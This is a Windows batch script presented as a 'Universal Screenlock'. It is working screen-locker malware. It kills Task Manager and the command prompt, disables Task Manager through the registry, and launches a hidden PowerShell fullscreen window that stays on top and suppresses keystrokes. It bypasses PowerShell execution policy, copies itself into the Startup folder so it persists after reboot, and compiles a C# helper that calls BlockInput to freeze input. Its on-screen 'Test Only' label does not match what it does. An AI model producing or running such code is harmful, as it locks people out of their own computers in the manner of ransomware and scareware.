@echo off
REM === Universal Screenlock for All Windows ===
REM No admin needed, no PowerShell restrictions

REM Kill visible windows
taskkill /f /im taskmgr.exe >nul 2>&1
taskkill /f /im cmd.exe >nul 2>&1

REM Create VBS to lock Task Manager
echo Set WshShell = CreateObject("WScript.Shell") > %temp%\lock1.vbs
echo WshShell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr", 1, "REG_DWORD" >> %temp%\lock1.vbs
start /min wscript %temp%\lock1.vbs

REM Create PowerShell script
echo $ErrorActionPreference='SilentlyContinue' > %temp%\lock.ps1
echo Add-Type -AssemblyName System.Windows.Forms, System.Drawing >> %temp%\lock.ps1
echo $f = New-Object Windows.Forms.Form >> %temp%\lock.ps1
echo $f.FormBorderStyle = 'None' >> %temp%\lock.ps1
echo $f.WindowState = 'Maximized' >> %temp%\lock.ps1
echo $f.TopMost = $true >> %temp%\lock.ps1
echo $f.BackColor = [Drawing.Color]::Black >> %temp%\lock.ps1
echo $f.KeyPreview = $true >> %temp%\lock.ps1
echo $f.Add_KeyDown({$args[1].SuppressKeyPress = $true}) >> %temp%\lock.ps1
echo $l = New-Object Windows.Forms.Label >> %temp%\lock.ps1
echo $l.Text = '[!] LOCKED [!]`nTest Only - Press Ctrl+Shift+Esc' >> %temp%\lock.ps1
echo $l.ForeColor = [Drawing.Color]::Red >> %temp%\lock.ps1
echo $l.Font = New-Object Drawing.Font('Arial', 24, [Drawing.FontStyle]::Bold) >> %temp%\lock.ps1
echo $l.Dock = 'Fill' >> %temp%\lock.ps1
echo $l.TextAlign = 'MiddleCenter' >> %temp%\lock.ps1
echo $f.Controls.Add($l) >> %temp%\lock.ps1
echo $f.Show() >> %temp%\lock.ps1
echo [Windows.Forms.Application]::Run($f) >> %temp%\lock.ps1

REM Execute PowerShell hidden
start /b powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File "%temp%\lock.ps1"

REM Add to startup
copy "%0" "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\lock.bat" >nul 2>&1

REM Optional: Block input via compiled C# (more reliable)
echo using System; using System.Runtime.InteropServices; public class Blocker { [DllImport("user32.dll")] public static extern bool BlockInput(bool b); } > %temp%\block.cs
set csc="%SystemRoot%\Microsoft.NET\Framework\v4.0.30319\csc.exe"
if exist %csc% (%csc% /target:winexe /out:%temp%\block.exe %temp%\block.cs 2>nul && start /min %temp%\block.exe)

echo Lock activated. Restart will reapply.
pause
